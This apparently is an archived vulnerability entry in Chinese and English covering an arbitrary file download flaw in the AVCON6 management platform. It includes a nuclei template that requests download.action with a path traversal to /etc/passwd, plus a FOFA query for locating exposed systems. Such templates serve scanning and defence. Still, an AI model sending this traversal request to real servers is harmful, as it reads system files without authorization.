---
title: 'avcon6-lfi: AVCON6 - Arbitrary File Download'
cve: ''
severity: 高危
type: ''
vendor: ''
product: avcon6
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/avcon6-lfi.yaml
biupoc_url: https://poc.biu.life/ti/WdltCbZ0G-WjhNNOHLHz32mS2faGS_lOJg5HDpLMqO-xlhteWSbplaAPmHdPRawg_mXawIc_UjRUEaZfChXUHES4jng
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/avcon6-download-action-lfi.yaml
- https://qkl.seebug.org/category/arbitrary-file-download
- https://github.com/HimmelAward/Goby_POC/blob/main/README.md
- https://gitee.com/mangfu26/nuclei-templates/blob/main/README.md
- https://github.com/projectdiscovery/nuclei-templates/issues/13131
- https://gitee.com/xqdd/nuclei-templates
---

# avcon6-lfi: AVCON6 - Arbitrary File Download

> 数据来源：[BiuPoC](https://poc.biu.life/ti/WdltCbZ0G-WjhNNOHLHz32mS2faGS_lOJg5HDpLMqO-xlhteWSbplaAPmHdPRawg_mXawIc_UjRUEaZfChXUHES4jng) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：avcon6
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

File Download vulnerability in the download.action of the AVCON6 system management platform, through which an attacker can download arbitrary files from the server

## PoC

```yaml
id: avcon6-lfi

info:
  name: AVCON6 - Arbitrary File Download
  author: DhiyaneshDk
  severity: high
  description: |
    File Download vulnerability in the download.action of the AVCON6 system management platform, through which an attacker can download arbitrary files from the server
  reference:
    - https://github.com/Threekiii/Awesome-POC/blob/master/Web%E5%BA%94%E7%94%A8%E6%BC%8F%E6%B4%9E/AVCON6%20%E7%B3%BB%E7%BB%9F%E7%AE%A1%E7%90%86%E5%B9%B3%E5%8F%B0%20download.action%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8B%E8%BD%BD%E6%BC%8F%E6%B4%9E.md
  classification:
    cwe-id: CWE-23,CWE-73
  metadata:
    verified: true
    max-request: 1
    fofa-query: app="AVCON-6"
  tags: avcon6,lfi,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/download.action?filename=../../../../../../etc/passwd"

    matchers-condition: and
    matchers:
      - type: regex
        part: body
        regex:
          - "root:.*:0:0:"

      - type: word
        part: header
        words:
          - "application/octet-stream"
          - "filename="
        condition: and

      - type: status
        status:
          - 200
# digest: 490a0046304402204ca2d8f896fad6cd4682cf7fe47ea8324f53bb30ed4851b890de5ab65c62bd2e022061c220b4361462349e665ace3786d79dc160cda538f6c6fbfdb2b1eb1919b31a:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_avcon6-lfi-avcon6-arbitrary-file-download.yaml`](../../pocs/2025/2025_avcon6-lfi-avcon6-arbitrary-file-download.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/avcon6-lfi.yaml
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/avcon6-download-action-lfi.yaml
- https://qkl.seebug.org/category/arbitrary-file-download
- https://github.com/HimmelAward/Goby_POC/blob/main/README.md
- https://gitee.com/mangfu26/nuclei-templates/blob/main/README.md
- https://github.com/projectdiscovery/nuclei-templates/issues/13131
- https://gitee.com/xqdd/nuclei-templates
